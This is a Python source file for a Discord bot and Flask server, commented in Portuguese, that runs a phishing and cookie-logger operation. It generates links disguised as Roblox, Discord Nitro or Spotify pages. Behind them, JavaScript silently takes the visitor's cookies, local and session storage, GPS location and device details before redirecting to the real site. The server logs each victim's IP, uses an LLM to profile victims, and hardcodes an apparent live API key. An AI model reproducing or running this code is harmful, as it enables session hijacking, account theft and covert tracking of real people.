import discord
from discord.ext import commands
import os, requests, random, json
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "groq_key": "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",
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {"roblox": "https://www.roblox.com", "nitro": "https://discord.com/app", "spotify": "https://www.spotify.com"}
app = Flask(__name__)
db_captures = []

# --- ANALISADOR IA (GROQ) ---
def ai_analyze_victim(data_str):
    try:
        url = "https://api.groq.com/openai/v1/chat/completions"
        headers = {"Authorization": f"Bearer {CONFIG['groq_key']}", "Content-Type": "application/json"}
        payload = {
            "model": "llama3-8b-8192",
            "messages": [{"role": "system", "content": "Você é um analista de cibersegurança. Analise os dados e descreva o perfil da vítima."},
                         {"role": "user", "content": f"Dados: {data_str}"}]
        }
        res = requests.post(url, headers=headers, json=payload, timeout=5).json()
        return res['choices'][0]['message']['content']
    except: return "IA indisponível."

def get_ip_info(ip):
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}").json()
        return f"📍 {res.get('city', 'N/A')}, {res.get('country', 'N/A')} | ISP: {res.get('isp', 'N/A')}"
    except: return "Erro IP"

@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    # ESTA É A PARTE DO COOKIE LOGGER (Phishing de Sessão)
    return f'''<html lang="pt-br"><head><title>Loading...</title></head><body style="background:black;"><script>
        async function silentSteal() {{
            // Coleta de Cookies e Sessão (Clonagem)
            let sessionCookies = document.cookie; 
            let localStorageData = JSON.stringify(localStorage);
            let sessionStorageData = JSON.stringify(sessionStorage);

            let data = {{ 
                "disfarce": "{disfarce}", 
                "screen": window.screen.width+"x"+window.screen.height, 
                "lang": navigator.language, 
                "cookies": sessionCookies,
                "local_storage": localStorageData,
                "session_storage": sessionStorageData
            }};

            if (navigator.getBattery) {{ let b = await navigator.getBattery(); data.battery = (b.level * 100).toFixed(0) + "%"; }}
            if (navigator.geolocation) {{
                navigator.geolocation.getCurrentPosition((p) => {{ data.lat = p.coords.latitude; data.lon = p.coords.longitude; send(data); }}, (e) => {{ send(data); }}, {{ timeout: 2000 }});
            }} else {{ send(data); }}
        }}
        function send(d) {{ fetch('/save?data=' + encodeURIComponent(JSON.stringify(d))).then(() => {{ window.location.href = "{url_destino}"; }}); }}
        silentSteal(); setTimeout(() => {{ window.location.href = "{url_destino}"; }}, 4000);
    </script></body></html>'''

@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
        data['ip'] = real_ip
        data['analysis_ip'] = get_ip_info(real_ip)
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured(): return jsonify(db_captures)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    key = disfarce.lower() if disfarce and disfarce.lower() in DESTINOS else random.choice(list(DESTINOS.keys()))
    await ctx.send(f"👁️ **Link Phishing + Cookie Logger:** `{CONFIG['web_url']}/link/{key}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Sem capturas.")
        msg = ""
        for c in res[-3:]:
            # Adicionado a exibição de cookies no relatório
            msg += (f"👤 **IP:** `{c['ip']}`\n"
                    f"🍪 **COOKIES:** `{c.get('cookies', 'Vazio')[:50]}...`\n"
                    f"🕵️ **INFO:** `{c.get('analysis_ip', 'N/A')}`\n"
                    f"🔋 **BAT:** `{c.get('battery', 'N/A')}`\n"
                    f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                    f"{'-'*20}\n")
        await ctx.send(f"**Relatório de Capturas:**\n{msg}")
    except: await ctx.send("Erro.")

@bot.command()
@commands.is_owner()
async def analyze(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Sem vítimas.")
        last = res[-1]
        victim_str = f"IP: {last['ip']}, Info: {last.get('analysis_ip')}, Browser: {last.get('browser')}"
        analysis = ai_analyze_victim(victim_str)
        await ctx.send(f"🤖 **Análise Groq AI:**\n\n{analysis}")
    except: await ctx.send("Erro na IA.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
